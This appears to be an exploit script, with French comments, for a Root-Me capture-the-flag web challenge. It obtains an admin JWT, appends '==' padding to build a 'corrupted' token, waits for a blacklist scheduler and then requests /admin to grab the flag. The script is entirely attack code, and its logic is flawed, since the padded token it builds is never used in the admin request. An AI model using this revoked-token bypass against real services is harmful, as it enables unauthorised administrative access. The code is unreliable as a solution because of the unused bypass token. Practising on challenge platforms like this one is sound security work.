import requests
import time

BASE_URL = "http://challenge01.root-me.org/web-serveur/ch63"

def exploit():
    print("1. Obtention d'un token via /login...")
    login_resp = requests.post(f"{BASE_URL}/login",
                              json={"username": "admin", "password": "admin"})
    
    if login_resp.status_code != 200:
        print(f"Échec de login: {login_resp.text}")
        return
    
    original_token = login_resp.json()['access_token']
    print(f"Token obtenu: {original_token[:50]}...")
    
    # Créer une version avec padding incorrect
    corrupted_token = original_token + "=="
    print(f"Token corrompu (avec '=='): {corrupted_token[:50]}...")
    
    print("\n2. Attente que le scheduler nettoie la blacklist (12 secondes)...")
    time.sleep(12)
    
    print("\n3. Tentative d'accès à /admin avec le token original...")
    headers = {"Authorization": f"Bearer {original_token}"}
    admin_resp = requests.get(f"{BASE_URL}/admin", headers=headers)
    
    print(f"Réponse: {admin_resp.status_code}")
    print(f"Contenu: {admin_resp.text}")
    
    if "Congratzzzz" in admin_resp.text or "flag" in admin_resp.text.lower():
        print("\n✅ SUCCÈS ! Flag obtenu !")
    else:
        print("\n❌ Échec. Essayez avec plus de temps d'attente.")

if __name__ == "__main__":
    exploit()
